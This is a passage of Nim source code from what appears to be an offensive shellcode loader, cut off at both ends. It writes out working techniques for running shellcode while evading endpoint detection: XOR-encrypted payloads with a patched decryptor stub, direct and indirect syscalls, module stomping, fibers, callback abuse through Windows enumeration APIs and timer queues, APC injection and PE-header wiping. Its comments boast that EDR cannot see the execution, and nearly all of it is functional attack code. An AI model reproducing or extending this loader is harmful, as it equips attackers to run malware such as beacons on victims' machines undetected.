              quit(1)

            when defined(VERBOSE):
              echo "[+] Manual fibers + Caro-Kann execution complete"

          elif USE_CARO_INLINE:
            # Manual Fibers + Caro-XOR2: Ultimate stealth with inline stub
            when defined(VERBOSE):
              echo "[*] === MANUAL FIBERS + CARO-XOR2 (ULTIMATE STEALTH!) ==="
              echo "[*] NO WinAPI fiber calls + inline encrypted stub + stack pivot!"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            if not fibersManualCaroKannXor2(shellcode, xorKey):
              when defined(VERBOSE):
                echo "[!] Manual fibers + Caro-XOR2 execution failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Manual fibers + Caro-XOR2 execution complete"

          else:
            # Plain manual fibers - no encryption
            when defined(VERBOSE):
              echo "[*] === MANUAL FIBERS (NO WINAPI) ==="
              echo "[*] Direct stack pivot - completely invisible to EDR!"
              echo "[*] NO CreateFiber, NO ConvertThreadToFiber - pure assembly!"

            if not fibersManualExecute(shellcode):
              when defined(VERBOSE):
                echo "[!] Manual fibers execution failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Manual fibers execution complete"

        # === FIBERS EXECUTION MODE (HIGHEST PRIORITY - USER-MODE ONLY) ===
        elif USE_FIBERS:
          # Check for Fibers combinations (prioritize triple combo > dual > plain)
          when USE_MODULE_STOMPING and USE_CARO_KANN:
            # FIBERS + MODULE STOMPING + CARO-KANN: Ultimate stealth combination
            when defined(VERBOSE):
              echo "[*] Fibers + Module Stomping + Caro-Kann mode (ULTIMATE STEALTH!)"
              echo &"[*] DLL: {MODULE_STOMP_DLL}"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
              echo "[*] Memory attribution to combase.dll"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            if not fibersModuleStompCaroKann(shellcode, MODULE_STOMP_DLL, xorKey):
              when defined(VERBOSE):
                echo "[!] Fibers + Module Stomping + Caro-Kann failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers + Module Stomping + Caro-Kann complete (ULTIMATE STEALTH!)"

          elif USE_MODULE_STOMPING and USE_CARO_INLINE:
            # FIBERS + MODULE STOMPING + CARO-XOR2: Ultimate stealth combination
            when defined(VERBOSE):
              echo "[*] Fibers + Module Stomping + Caro-Kann Inline (polymorphic) mode (ULTIMATE STEALTH!)"
              echo &"[*] DLL: {MODULE_STOMP_DLL}"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
              echo "[*] Memory attribution to combase.dll"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            if not fibersModuleStompCaroKannXor2(shellcode, MODULE_STOMP_DLL, xorKey):
              when defined(VERBOSE):
                echo "[!] Fibers + Module Stomping + Caro-XOR2 failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers + Module Stomping + Caro-XOR2 complete (ULTIMATE STEALTH!)"

          elif USE_MODULE_STOMPING:
            # FIBERS + MODULE STOMPING: Memory attribution + user-mode execution
            when defined(VERBOSE):
              echo "[*] Fibers + Module Stomping mode"
              echo &"[*] DLL: {MODULE_STOMP_DLL}"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"
              echo "[*] Memory attribution to combase.dll"

            if not fibersModuleStomp(shellcode, MODULE_STOMP_DLL):
              when defined(VERBOSE):
                echo "[!] Fibers + Module Stomping failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers + Module Stomping complete"

          elif USE_CARO_INLINE:
            # FIBERS + CARO-KANN XOR2: Inline stub + user-mode threading
            when defined(VERBOSE):
              echo "[*] Fibers + Caro-Kann Inline (polymorphic) mode"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            if not fibersCaroKannXor2(shellcode, xorKey):
              when defined(VERBOSE):
                echo "[!] Fibers + Caro-Kann Inline (polymorphic) failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers + Caro-Kann Inline (polymorphic) complete"

          elif USE_CARO_KANN:
            # FIBERS + CARO-KANN: Maximum stealth combination
            when defined(VERBOSE):
              echo "[*] Fibers + Caro-Kann mode (MAXIMUM STEALTH!)"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"
              echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

            # Generate random XOR key
            var xorKey: uint32 = cast[uint32](rand(high(int)))

            if not fibersCaroKann(shellcode, xorKey):
              when defined(VERBOSE):
                echo "[!] Fibers + Caro-Kann failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers + Caro-Kann complete"

          else:
            # PLAIN FIBERS: Simple fiber execution
            when defined(VERBOSE):
              echo "[*] Fibers execution mode"
              echo "[*] User-mode threading (EDR kernel drivers CANNOT see fiber switches)"

            if not fibersExecute(shellcode):
              when defined(VERBOSE):
                echo "[!] Fibers execution failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Fibers execution complete"

        # Declare baseAddr for callback execution
        var baseAddr: PVOID

        # Check if Caro-Kann Inline (polymorphic) + Callback Chain combination
        when USE_CARO_INLINE and USE_CALLBACK_CHAIN and not USE_FIBERS:
          # === CARO-KANN XOR2 + CALLBACK CHAIN ===
          when defined(VERBOSE):
            echo "[*] Using Caro-Kann Inline (polymorphic) + Callback Chain"
            echo "[*] MAXIMUM DEPTH + ENCRYPTION: 14 callbacks → Caro stub → decrypt → execute"

          # Generate random XOR key
          var xorKey: uint32 = cast[uint32](rand(high(int)))

          # Setup Caro-Kann Inline (polymorphic) (allocate memory, encrypt, generate stub)
          let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[!] setupCaroKannXor2 failed"
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Caro-Kann Inline stub ready at 0x{cast[ByteAddress](stubAddr):X}"
            echo &"[*] Stub size: {stubSize} bytes"
            echo "[*] Starting callback chain..."

          # Point callback chain to the decryptor stub (NOT shellcode directly)
          baseAddr = stubAddr

        # Check if Caro-Kann Inline (polymorphic) + Callbacks combination
        elif USE_CARO_INLINE and (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES) and not USE_FIBERS:
          # === CARO-KANN XOR2 + CALLBACKS ===
          when defined(VERBOSE):
            echo "[*] Using Caro-Kann Inline (polymorphic) + Callback execution"
            echo "[*] Callback will execute inline decryptor stub"

          # Generate random XOR key
          var xorKey: uint32 = cast[uint32](rand(high(int)))

          # Setup Caro-Kann Inline (polymorphic) (allocate memory, encrypt, generate stub)
          let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[!] setupCaroKannXor2 failed"
            quit(1)

          when defined(VERBOSE):
            echo &"[+] Caro-Kann Inline (polymorphic) stub ready at 0x{cast[ByteAddress](stubAddr):X}"

          # Point callback to the decryptor stub
          baseAddr = stubAddr

        # Check if Caro-Kann (static stub) + Callback Chain combination
        elif USE_CARO_KANN and USE_CALLBACK_CHAIN and not USE_FIBERS:
          # === CARO-KANN (STATIC STUB) + CALLBACK CHAIN ===
          when defined(VERBOSE):
            echo "[*] Using Caro-Kann (static stub) + Callback Chain"
            echo "[*] 14 callbacks → static Caro stub → decrypt → execute"

          # XOR encrypt shellcode
          let xorKey = uint32(rand(high(int32)))
          let encryptedShellcode = xorEncrypt(shellcode, xorKey)

          when defined(VERBOSE):
            echo &"[*] XOR encrypted shellcode with key: {xorKey:#x}"

          # Allocate RW memory for encrypted shellcode
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr payloadAddr,
              0,
              addr payloadSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)
          else:
            payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for encrypted payload at: {cast[int](payloadAddr):#x}"

          # Write encrypted shellcode
          copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

          # Load Caro-Kann decryptor stub
          let stubData = loadCaroKannStub()
          var patchedStub = stubData

          when defined(VERBOSE):
            echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

          # Patch Caro-Kann stub using existing patching function
          patchCaroKannStub(patchedStub, payloadAddr, encryptedShellcode.len, xorKey)

          # Allocate memory for stub
          var stubAddr: PVOID = nil
          var stubSize: SIZE_T = cast[SIZE_T](patchedStub.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status2 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr stubAddr,
              0,
              addr stubSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_EXECUTE_READWRITE
            )
            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory for stub failed: {status2:#x}"
              quit(1)
          else:
            stubAddr = VirtualAlloc(nil, stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
            if stubAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc for stub failed"
              quit(1)

          # Copy stub to memory
          copyMem(stubAddr, unsafeAddr patchedStub[0], patchedStub.len)

          when defined(VERBOSE):
            echo &"[+] Caro-Kann stub copied to: {cast[int](stubAddr):#x}"

          # Point callback chain to the decryptor stub
          baseAddr = stubAddr

        # Check if Caro-Kann + Callbacks combination
        elif USE_CARO_KANN and (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES) and not USE_FIBERS:
          # === CARO-KANN + CALLBACKS ===
          when defined(VERBOSE):
            echo "[*] Using Caro-Kann + Callback execution"
            echo "[*] Callback will execute decryptor stub (not shellcode directly)"

          # XOR encrypt shellcode
          let xorKey = uint32(rand(high(int32)))
          let encryptedShellcode = xorEncrypt(shellcode, xorKey)

          when defined(VERBOSE):
            echo &"[*] XOR encrypted shellcode with key: {xorKey:#x}"

          # Allocate RW memory for encrypted shellcode
          var payloadAddr: PVOID = nil
          var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr payloadAddr,
              0,
              addr payloadSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)
          else:
            payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if payloadAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for encrypted payload at: {cast[int](payloadAddr):#x}"

          # Write encrypted shellcode
          copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

          # Load Caro-Kann decryptor stub
          let stubData = loadCaroKannStub()
          var patchedStub = stubData

          when defined(VERBOSE):
            echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

          # Patch the stub with shellcode address, size, and XOR key
          # Using the CORRECT egg patterns from working remote Caro-Kann:
          # Egg 1: 0x88 x 6 (shellcode address)
          # Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
          # Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode size)
          # Egg 4: 0x14 0xFF 0x13 0xDE (XOR key)

          # Find and patch eggs
          when defined(VERBOSE):
            echo &"[*] Patching Caro-Kann stub eggs with shellcode address: {cast[int](payloadAddr):#x}"

          # Find and patch Egg 1: 0x88 x 6
          var eggIndex = 0
          for i in 0..<(patchedStub.len - 5):
            if patchedStub[i] == 0x88 and patchedStub[i+1] == 0x88 and patchedStub[i+2] == 0x88 and
               patchedStub[i+3] == 0x88 and patchedStub[i+4] == 0x88 and patchedStub[i+5] == 0x88:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr payloadAddr, 8)
            when defined(VERBOSE):
              echo "[+] Patched Egg 1 with shellcode address"

          # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 12):
            if patchedStub[i] == 0x49 and patchedStub[i+1] == 0xBA and
               patchedStub[i+2] == 0x00 and patchedStub[i+3] == 0x00 and patchedStub[i+4] == 0x00 and
               patchedStub[i+5] == 0x00 and patchedStub[i+6] == 0x00 and patchedStub[i+7] == 0x00 and
               patchedStub[i+8] == 0x00 and patchedStub[i+9] == 0x00 and
               patchedStub[i+10] == 0x41 and patchedStub[i+11] == 0xFF and patchedStub[i+12] == 0xE2:
              eggIndex = i + 2  # 0x00 bytes start at position +2
              when defined(VERBOSE):
                echo &"[*] Found Egg 2 (jump addr) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr payloadAddr, 8)
            when defined(VERBOSE):
              echo "[+] Patched Egg 2 with jump address"

          # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode length as DWORD)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 3):
            if patchedStub[i] == 0xDE and patchedStub[i+1] == 0xAD and
               patchedStub[i+2] == 0x10 and patchedStub[i+3] == 0xAF:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
              break

          if eggIndex > 0:
            var size32: uint32 = cast[uint32](encryptedShellcode.len)
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr size32, 4)
            when defined(VERBOSE):
              echo &"[+] Patched Egg 3 with shellcode size: {encryptedShellcode.len}"

          # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key as DWORD)
          eggIndex = 0
          for i in 0..<(patchedStub.len - 3):
            if patchedStub[i] == 0x14 and patchedStub[i+1] == 0xFF and
               patchedStub[i+2] == 0x13 and patchedStub[i+3] == 0xDE:
              eggIndex = i
              when defined(VERBOSE):
                echo &"[*] Found Egg 4 (XOR key) at index: {i}"
              break

          if eggIndex > 0:
            copyMem(unsafeAddr patchedStub[eggIndex], unsafeAddr xorKey, 4)
            when defined(VERBOSE):
              echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"

          # Allocate RW memory for patched stub
          var stubAddr: PVOID = nil
          var stubSize: SIZE_T = cast[SIZE_T](patchedStub.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status2 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr stubAddr,
              0,
              addr stubSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )
            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status2:#x}"
              quit(1)
          else:
            stubAddr = VirtualAlloc(nil, stubSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if stubAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated RW memory for stub at: {cast[int](stubAddr):#x}"

          # Write patched stub
          copyMem(stubAddr, unsafeAddr patchedStub[0], patchedStub.len)

          when defined(VERBOSE):
            echo &"[+] Wrote {patchedStub.len} bytes of decryptor stub"

          # Protect stub to RX
          var oldProtectStub: ULONG
          var protectSizeStub: SIZE_T = stubSize
          var protectAddrStub: PVOID = stubAddr

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status3 = NtProtectVirtualMemory(
              cast[HANDLE](-1),
              addr protectAddrStub,
              addr protectSizeStub,
              PAGE_EXECUTE_READ,
              addr oldProtectStub
            )
            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory failed: {status3:#x}"
              quit(1)
          else:
            if VirtualProtect(stubAddr, stubSize, PAGE_EXECUTE_READ, addr oldProtectStub) == 0:
              when defined(VERBOSE):
                echo "[!] VirtualProtect failed"
              quit(1)

          when defined(VERBOSE):
            echo "[+] Protected stub to RX (clean executable memory)"

          # Set baseAddr to stub address for callback execution
          baseAddr = stubAddr

        else:
          # === NORMAL CALLBACK/THREAD EXECUTION (no Caro-Kann) ===

          # Allocate memory
          baseAddr = nil
          var regionSize: SIZE_T = cast[SIZE_T](shellcode.len)

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status1 = NtAllocateVirtualMemory(
              cast[HANDLE](-1),
              addr baseAddr,
              0,
              addr regionSize,
              MEM_COMMIT or MEM_RESERVE,
              PAGE_READWRITE
            )

            if status1 != 0:
              when defined(VERBOSE):
                echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
              quit(1)
            else:
              when defined(VERBOSE):
                echo &"[+] NtAllocateVirtualMemory success: {status1:#x}"
          else:
            when defined(iatHashing):
              baseAddr = getVirtualAlloc()(nil, regionSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            else:
              baseAddr = VirtualAlloc(nil, regionSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
            if baseAddr == nil:
              when defined(VERBOSE):
                echo "[!] VirtualAlloc failed"
              quit(1)

          when defined(VERBOSE):
            echo &"[+] Allocated memory at: {cast[int](baseAddr):#x}"

          # Write shellcode
          copyMem(baseAddr, unsafeAddr shellcode[0], shellcode.len)

          # Make executable
          var oldProtect: ULONG
          var protectSize: SIZE_T = regionSize
          var protectAddr: PVOID = baseAddr

          when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
            let status2 = NtProtectVirtualMemory(
              cast[HANDLE](-1),
              addr protectAddr,
              addr protectSize,
              PAGE_EXECUTE_READ,
              addr oldProtect
            )

            if status2 != 0:
              when defined(VERBOSE):
                echo &"[!] NtProtectVirtualMemory failed: {status2:#x}"
              quit(1)
            else:
              when defined(VERBOSE):
                echo &"[+] NtProtectVirtualMemory success: {status2:#x}"
          else:
            when defined(iatHashing):
              if getVirtualProtect()(baseAddr, regionSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
                when defined(VERBOSE):
                  echo "[!] VirtualProtect failed"
                quit(1)
            else:
              if VirtualProtect(baseAddr, regionSize, PAGE_EXECUTE_READ, addr oldProtect) == 0:
                when defined(VERBOSE):
                  echo "[!] VirtualProtect failed"
                quit(1)

          when defined(VERBOSE):
            echo "[+] Changed memory protection to RX"

        # Wipe PE headers before execution (only safe for callback paths — no CreateThread needed)
        # For default thread-based execution, wipe happens after thread creation (see else: block below)
        when USE_WIPE_HEADERS and (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES or
                                    USE_ENUM_CHILD_WINDOWS or USE_ENUM_UI_LANGUAGES or
                                    USE_TIMER_CALLBACK or USE_CALLBACK_CHAIN or USE_TAIL_CALL_CHAIN or
                                    USE_FIBERS or USE_FIBERS_MANUAL):
          block wipeHeadersCallback:
            when defined(VERBOSE):
              echo "[*] Wiping PE headers from memory"
            var headerBase: PVOID = cast[PVOID](GetModuleHandleA(nil))
            var headerSize: SIZE_T = 0x1000
            var oldHeaderProtect: ULONG
            if VirtualProtect(headerBase, headerSize, PAGE_READWRITE, addr oldHeaderProtect) != 0:
              zeroMem(headerBase, 0x1000)
              discard VirtualProtect(headerBase, headerSize, oldHeaderProtect, addr oldHeaderProtect)
              when defined(VERBOSE):
                echo "[+] PE headers zeroed (first 4096 bytes)"
            else:
              when defined(VERBOSE):
                echo "[!] VirtualProtect on PE headers failed - skipping wipe"

        # Execute shellcode
        when USE_ENUM_MONITORS:
          # Use EnumDisplayMonitors callback execution (no thread creation!)
          when defined(VERBOSE):
            echo "[*] Using EnumDisplayMonitors callback execution"
            echo "[*] Shellcode will execute as callback (no CreateThread)"

          # Call EnumDisplayMonitors with our shellcode as the callback
          # The API expects: BOOL CALLBACK MonitorEnumProc(HMONITOR, HDC, LPRECT, LPARAM)
          # Most shellcode ignores these parameters and just executes
          let result = EnumDisplayMonitors(
            cast[HDC](0),                                  # NULL - enumerate all displays
            nil,                                           # NULL - no clipping rectangle
            cast[MONITORENUMPROC](baseAddr),              # Our shellcode as callback
            cast[LPARAM](0)                                # No user data
          )

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumDisplayMonitors returned successfully"
            else:
              echo "[!] EnumDisplayMonitors returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_ENUM_FONTS:
          # Use EnumFontFamilies callback execution (no thread creation!)
          when defined(VERBOSE):
            echo "[*] Using EnumFontFamilies callback execution"
            echo "[*] Shellcode will execute as callback (no CreateThread)"

          # Get device context for the desktop
          let hdc = GetDC(cast[HWND](0))  # NULL = desktop window
          if hdc == 0:
            when defined(VERBOSE):
              echo "[!] GetDC failed"
            quit(1)

          # Call EnumFontFamiliesA with our shellcode as the callback
          # The API expects: int CALLBACK EnumFontFamProc(ENUMLOGFONT*, NEWTEXTMETRIC*, DWORD, LPARAM)
          # Most shellcode ignores these parameters and just executes
          let result = EnumFontFamiliesA(
            hdc,                                           # Device context
            nil,                                           # NULL = enumerate all font families
            cast[FONTENUMPROC](baseAddr),                 # Our shellcode as callback
            cast[LPARAM](0)                                # No user data
          )

          # Release device context
          discard ReleaseDC(cast[HWND](0), hdc)

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumFontFamiliesA returned successfully"
            else:
              echo "[!] EnumFontFamiliesA returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_ENUM_LOCALES:
          # Use EnumSystemLocales callback execution (no thread creation!)
          when defined(VERBOSE):
            echo "[*] Using EnumSystemLocales callback execution"
            echo "[*] Shellcode will execute as callback (no CreateThread)"

          # Call EnumSystemLocalesA with our shellcode as the callback
          # The API expects: BOOL CALLBACK EnumLocalesProc(LPSTR lpLocaleString)
          # Most shellcode ignores the parameter and just executes
          const LCID_INSTALLED: DWORD = 0x00000001  # Enumerate installed locales
          let result = EnumSystemLocalesA(
            cast[LOCALE_ENUMPROC](baseAddr),              # Our shellcode as callback
            LCID_INSTALLED                                 # Enumerate installed locales
          )

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumSystemLocalesA returned successfully"
            else:
              echo "[!] EnumSystemLocalesA returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_ENUM_CHILD_WINDOWS:
          # Use EnumChildWindows callback execution (no thread creation!)
          when defined(VERBOSE):
            echo "[*] Using EnumChildWindows callback execution"
            echo "[*] Shellcode will execute as callback for each child of desktop window"

          # GetDesktopWindow always has children - callback fires immediately
          let hDesktop = GetDesktopWindow()
          let result = EnumChildWindows(
            hDesktop,
            cast[WNDENUMPROC](baseAddr),
            cast[LPARAM](0)
          )

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumChildWindows returned successfully"
            else:
              echo "[!] EnumChildWindows returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_ENUM_UI_LANGUAGES:
          # Use EnumUILanguagesW callback execution (no thread creation!)
          when defined(VERBOSE):
            echo "[*] Using EnumUILanguagesW callback execution"
            echo "[*] Shellcode will execute as callback for each installed UI language"

          # MUI_LANGUAGE_NAME = 0x8; Windows always has at least one language installed
          const MUI_LANGUAGE_NAME: DWORD = 0x8
          let result = EnumUILanguagesW(
            cast[UILANGUAGE_ENUMPROCW](baseAddr),
            MUI_LANGUAGE_NAME,
            cast[LONG_PTR](0)
          )

          when defined(VERBOSE):
            if result != 0:
              echo "[+] EnumUILanguagesW returned successfully"
            else:
              echo "[!] EnumUILanguagesW returned failure (shellcode may still have executed)"
            echo "[+] Execution complete"

        elif USE_TIMER_CALLBACK:
          # Use CreateTimerQueueTimer callback execution (no CreateThread!)
          when defined(VERBOSE):
            echo "[*] Using CreateTimerQueueTimer callback execution"
            echo "[*] No CreateThread — timer thread pool fires shellcode as callback"

          var hTimer: HANDLE
          # WT_EXECUTEINTIMERTHREAD = 0x20 — run in timer thread, not a new thread
          const WT_EXECUTEINTIMERTHREAD: ULONG = 0x00000020
          let ret = CreateTimerQueueTimer(
            addr hTimer,
            cast[HANDLE](0),                              # NULL = default timer queue
            cast[WAITORTIMERCALLBACK](baseAddr),
            nil,                                          # No parameter
            0,                                            # DueTime = 0 (fire immediately)
            0,                                            # Period = 0 (one-shot)
            WT_EXECUTEINTIMERTHREAD
          )

          if ret == 0:
            when defined(VERBOSE):
              echo "[!] CreateTimerQueueTimer failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] Timer callback registered — keeping process alive for execution"

          # Keep process alive so the timer thread can execute the callback
          discard WaitForSingleObject(cast[HANDLE](-1), INFINITE)

        elif USE_CALLBACK_CHAIN:
          # Use deep callback chain execution (14-level sequential chain)
          when defined(VERBOSE):
            echo "[*] Using Callback Chain execution (14-level deep)"
            echo "[*] No thread creation - API-driven sequential execution"
            echo &"[*] Chain depth: 14 callbacks"

          # Execute via callback chain
          if not executeViaCallbackChain(baseAddr, shellcode.len):
            when defined(VERBOSE):
              echo "[!] Callback chain execution failed"
            quit(1)

          when defined(VERBOSE):
            echo "[+] Callback chain execution complete"

        elif USE_TAIL_CALL_CHAIN:
          # Use tail-call chain execution (x64 ASM callstack spoofing)
          when defined(VERBOSE):
            echo "[*] Using Tail-Call Chain execution (x64 ASM callstack spoofing)"
            echo "[*] Chain: ThreadPool → FirstCallback → GenericCallback → Shellcode"
            echo "[*] Uses true tail calls (jmp not call) to create artificial call stacks"

          # Execute via tail-call chain
          # NOTE: This function never returns for beacons (infinite loop inside)
          if not executeViaTailCallChain(baseAddr, shellcode.len):
            when defined(VERBOSE):
              echo "[!] Tail-call chain execution failed"
            quit(1)

          # Never reached for beacons (infinite loop in executeViaTailCallChain)
          when defined(VERBOSE):
            echo "[+] Tail-call chain execution complete"

        else:
          # Traditional thread-based execution
          when defined(VERBOSE):
            echo "[*] Creating thread..."

          var hThread: HANDLE

          when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
            # BOTH MODES: Use QueueUserAPC technique for stealth
            when defined(VERBOSE):
              when USE_INDIRECT_SYSCALLS:
                echo "[*] Using QueueUserAPC with indirect syscalls (Freshy Calls)"
              elif USE_DIRECT_SYSCALLS:
                echo "[*] Using QueueUserAPC with direct syscalls (Hell's Gate)"

            # Create suspended thread using Windows API (not suspicious)
            hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](Sleep), cast[PVOID](INFINITE), CREATE_SUSPENDED, nil)
            if hThread == 0:
              when defined(VERBOSE):
                echo "[!] CreateThread failed"
              quit(1)

            when defined(VERBOSE):
              echo &"[+] Created suspended thread: {hThread:#x}"

            # Queue our shellcode as APC using SYSCALLS (the evasive part!)
            let status3 = NtQueueApcThread(
              hThread,
              baseAddr,         # APC routine = our shellcode
              nil,              # No arguments
              nil,
              nil
            )

            if status3 != 0:
              when defined(VERBOSE):
                echo &"[!] NtQueueApcThread failed: {status3:#x}"
              quit(1)
            else:
              when defined(VERBOSE):
                echo &"[+] NtQueueApcThread success: {status3:#x}"

            # Resume thread to execute APC (not suspicious)
            if ResumeThread(hThread) == cast[DWORD](-1):
              when defined(VERBOSE):
                echo "[!] ResumeThread failed"
              quit(1)

            when defined(VERBOSE):
              echo "[+] Thread resumed, APC executing"

          else:
            # Fallback to Windows API
            when defined(iatHashing):
              hThread = getCreateThread()(nil, 0, cast[LPTHREAD_START_ROUTINE](baseAddr), nil, 0, nil)
            else:
              hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](baseAddr), nil, 0, nil)
            if hThread == 0:
              when defined(VERBOSE):
                echo "[!] CreateThread failed"
              quit(1)

          when defined(VERBOSE):
            echo "[+] Thread created successfully"

          # Wipe PE headers now that thread is already running (safe — no more CreateThread needed)
          when USE_WIPE_HEADERS:
            block wipeHeadersThread:
              when defined(VERBOSE):
                echo "[*] Wiping PE headers from memory"
              var headerBase: PVOID = cast[PVOID](GetModuleHandleA(nil))
              var headerSize: SIZE_T = 0x1000
              var oldHeaderProtect: ULONG
              if VirtualProtect(headerBase, headerSize, PAGE_READWRITE, addr oldHeaderProtect) != 0:
                zeroMem(headerBase, 0x1000)
                discard VirtualProtect(headerBase, headerSize, oldHeaderProtect, addr oldHeaderProtect)
                when defined(VERBOSE):
                  echo "[+] PE headers zeroed (first 4096 bytes)"
              else:
                when defined(VERBOSE):
                  echo "[!] VirtualProtect on PE headers failed - skipping wipe"

          # Wait for thread
          when defined(iatHashing):
